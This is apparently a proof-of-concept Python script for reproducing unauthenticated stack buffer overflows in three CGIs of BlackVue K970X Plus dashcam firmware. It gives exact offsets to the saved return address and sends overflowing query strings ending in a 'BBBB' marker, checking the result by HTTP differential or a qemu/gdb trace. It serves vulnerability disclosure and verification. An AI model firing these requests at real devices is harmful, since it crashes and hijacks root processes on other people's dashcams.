#!/usr/bin/env python3
"""BlackVue K970X Plus v1.003 — Boa CGI stack buffer overflows (CVE batch).

Covers three separate CGIs in the firmware's web root /res/System/www, each with
its own unbounded stack copy of an attacker-controlled query value:

  CVE-2026-150458  blackvue_gps.cgi   del=<476 bytes>   saved LR at +476
  CVE-2026-151106  blackvue_log.cgi   path=d:<132 bytes> saved LR at +148
  (CVE-TBD)        blackvue_vod.cgi   path=d:<148 bytes> saved LR at +164

The request is unauthenticated: the firmware-generated /tmp/boa.conf carries
"AuthType None", so Boa runs every .cgi as root with no credentials.

What this PoC asserts
---------------------
A 502 from Boa alone is NOT proof of the overflow — Boa returns 502 for any CGI
that does not emit a valid CGI/1.1 header, including "I could not find the file
you asked for".  So every case here is a *differential*:

    benign request        -> the CGI answers with a proper CGI response (200)
    overflowing request   -> the CGI dies before writing headers  (502)

and, crucially, the benign leg must produce a real CGI body first.  Only then
does the 200 -> 502 transition mean "this process died on my input".

Where the benign leg cannot produce a body (gps.cgi needs a GPS directory it
can scandir; see README), the HTTP differential is unavailable and this script
reports FAIL with the reason instead of pretending.  Control-flow hijack for
those cases is proven separately, out of band, with qemu-arm-static + gdb:
see tools/gdb-cgi.sh and evidence/gdb-*.txt.

Usage
    python3 poc.py --target http://127.0.0.1:18880
    python3 poc.py --target http://127.0.0.1:18880 --cve CVE-2026-151106

Output contract (consumed by repro-verify.sh): the last line is
    REPRO_VERDICT: PASS|FAIL <one line of evidence>
Exit code 0 only when every requested case passed.
"""
import argparse
import os
import subprocess
import sys
import urllib.error
import urllib.request

MAX_BODY = 800

# marker placed exactly on the saved return-address slot
MARKER = "BBBB"
MARKER_AS_WORD = "0x42424242"

CASES = {
    "CVE-2026-150458": dict(
        cgi="blackvue_gps.cgi",
        benign="del=/app/sd/BlackVue",
        payload="del=" + "A" * 476 + MARKER,
        # gps.cgi scandir()s /app/sd/GPS before it prints anything, and that
        # scandir fails under qemu-user, so this CGI never emits a CGI body
        # here — meaning Boa's 502 cannot be distinguished from "no output for
        # a benign reason".  Control-flow hijack for this binary is evidenced
        # by tools/gdb-cgi.sh instead (pc=0x42424242).
        differential_available=False,
        note="offset 476 from the 64-byte stack buffer to saved LR",
    ),
    "CVE-2026-151106": dict(
        cgi="blackvue_log.cgi",
        benign="path=d:",
        payload="path=d:" + "A" * 132 + MARKER,
        differential_available=True,
        note="offset 148 from the 128-byte sprintf buffer to saved LR "
             "(132 bytes past the 16-byte \"/app/sd/BlackVue\" prefix)",
    ),
    "CVE-TBD-vod": dict(
        cgi="blackvue_vod.cgi",
        benign="path=d:",
        payload="path=d:" + "A" * 148 + MARKER,
        differential_available=True,
        note="offset 164 from the 128-byte sprintf buffer to saved LR "
             "(148 bytes past the 16-byte prefix)",
    ),
}


def http(url, timeout=15):
    """GET url, return (status, body_bytes).  Never raises."""
    req = urllib.request.Request(url, method="GET")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:                                    # noqa: BLE001
        return 0, f"<request failed: {e}>".encode()


def looks_like_cgi_output(body: bytes) -> bool:
    """A live CGI writes 'Content-Type: ...' (or at least a header line) first.

    This is the shape check that separates 'the CGI answered' from 'the CGI
    died and Boa synthesised a 502 page'.
    """
    head = body[:400].lstrip()
    if head.startswith(b"<HTML><HEAD><TITLE>502"):
        return False
    return head[:1].isalnum() or head.startswith(b"Content-Type")


def run_case(cve, base, root=None):
    c = CASES[cve]
    url = f"{base}/{c['cgi']}?{c['payload']}"
    print(f"\n=== {cve} — {c['cgi']} ===")
    print(f"  {c['note']}")
    print(f"  payload length: {len(c['payload'])} bytes")

    # --- liveness: the server must be up before and after -------------------
    st_idx0, _ = http(f"{base}/index.html")
    print(f"  [1] liveness before : GET /index.html -> {st_idx0}")
    if st_idx0 != 200:
        print("      server is not serving; cannot attribute any result")
        return False, f"{c['cgi']}: server not up (index {st_idx0})"

    # --- benign control -----------------------------------------------------
    st_b, body_b = http(f"{base}/{c['cgi']}?{c['benign']}")
    benign_ok = st_b == 200 and looks_like_cgi_output(body_b)
    print(f"  [2] benign control  : GET ?{c['benign']} -> {st_b}, "
          f"{len(body_b)}B, cgi-output={benign_ok}")
    if body_b:
        print(f"      body: {body_b[:120]!r}")

    # --- overflow ----------------------------------------------------------
    st_o, body_o = http(url)
    print(f"  [3] overflow request: GET ?{c['payload'][:40]}... -> {st_o}, "
          f"{len(body_o)}B")
    print(f"      body: {body_o[:120]!r}")

    # --- server still alive -------------------------------------------------
    st_idx1, _ = http(f"{base}/index.html")
    print(f"  [4] liveness after  : GET /index.html -> {st_idx1}")

    # --- verdict -----------------------------------------------------------
    if not c["differential_available"]:
        print(f"  [!] {c['cgi']} emits no CGI body in this harness, so the")
        print(f"      200-vs-502 differential is unavailable for it.")
        return check_pc_evidence(cve, root)

    if st_idx1 != 200:
        return False, f"{c['cgi']}: Boa itself died (index {st_idx1})"

    if not benign_ok:
        return False, (f"{c['cgi']}: benign control returned {st_b} without CGI "
                       f"output — cannot prove the overflow caused the crash")

    if st_o == 502 and len(body_o) < 300 and b"502 Bad Gateway" in body_o:
        return True, (f"{c['cgi']}: benign {st_b} (CGI answered) -> overflow "
                      f"{st_o} (CGI died before headers); Boa still 200")

    return False, (f"{c['cgi']}: overflow returned {st_o} "
                   f"(expected 502 from a dead CGI)")


def find_root():
    """Locate a firmware root that has qemu-arm-static and the CGI binaries."""
    here = os.path.dirname(os.path.abspath(__file__))
    for cand in ("/fw",
                 os.path.join(here, "..", "work", "rootfs"),
                 os.path.join(here, "..", "docker", "rootfs")):
        cand = os.path.normpath(cand)
        if (os.path.exists(os.path.join(cand, "usr/bin/qemu-arm-static"))
                and os.path.isdir(os.path.join(cand, "data/res/System/www"))):
            return cand
    return "/fw"


def check_pc_evidence(cve, root):
    """Prove the overwrite directly for binaries with no HTTP signal.

    blackvue_gps.cgi scandir()s /app/sd/GPS before printing anything, and that
    call fails under qemu-user, so it never emits a CGI body here — Boa's 502
    cannot be told apart from "no output for a benign reason".  For that binary
    we read the faulting PC out of qemu's gdb stub instead, which is the actual
    claim: the saved return address now holds attacker bytes.

    Runs verify-pc.py as a subprocess so this stays one self-contained PoC.
    """
    cgi = CASES[cve]["cgi"]
    verifier = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "verify-pc.py")
    if not os.path.exists(verifier):
        return False, (f"{cve}: no HTTP differential here and {verifier} is "
                       f"missing; nothing proves the overwrite for this binary")
    print(f"  [5] control-flow check: {verifier} {cgi} --root {root}")
    try:
        out = subprocess.run([sys.executable, verifier, cgi, "--root", root],
                             capture_output=True, text=True, timeout=180)
    except (OSError, subprocess.SubprocessError) as e:
        return False, f"{cve}: could not run the PC verifier: {e}"
    for line in out.stdout.splitlines():
        print(f"      {line}")
    if out.returncode == 0 and MARKER_AS_WORD in out.stdout:
        return True, (f"{cgi}: saved return address overwritten with "
                      f"{MARKER_AS_WORD} (pc read from qemu gdb stub); "
                      f"HTTP layer gives no differential here")
    return False, (f"{cve}: PC verifier did not show {MARKER_AS_WORD} "
                   f"(exit {out.returncode})")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    ap.add_argument("--cve", action="append", default=None,
                    help="restrict to one or more case keys")
    ap.add_argument("--root", default=None,
                    help="firmware root for the control-flow check; "
                         "auto-detected from /fw, ./work/rootfs, ./docker/rootfs "
                         "when omitted")
    args = ap.parse_args()
    base = args.target.rstrip("/")

    wanted = args.cve or list(CASES)
    unknown = [c for c in wanted if c not in CASES]
    if unknown:
        print(f"unknown case(s): {unknown}; known: {list(CASES)}")
        return 2

    results = []
    for cve in wanted:
        ok, evidence = run_case(cve, base, args.root or find_root())
        results.append((cve, ok, evidence))

    print("\n=== summary ===")
    for cve, ok, ev in results:
        print(f"  {'PASS' if ok else 'FAIL'}  {cve:<16} {ev}")

    passed = [r for r in results if r[1]]
    if passed and len(passed) == len(results):
        print(f"REPRO_VERDICT: PASS {len(passed)}/{len(results)} cases: "
              f"{'; '.join(r[2] for r in passed)}")
        return 0
    failed = [r for r in results if not r[1]]
    print(f"REPRO_VERDICT: FAIL {len(failed)}/{len(results)} cases did not "
          f"demonstrate the overflow: {'; '.join(r[2] for r in failed)}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
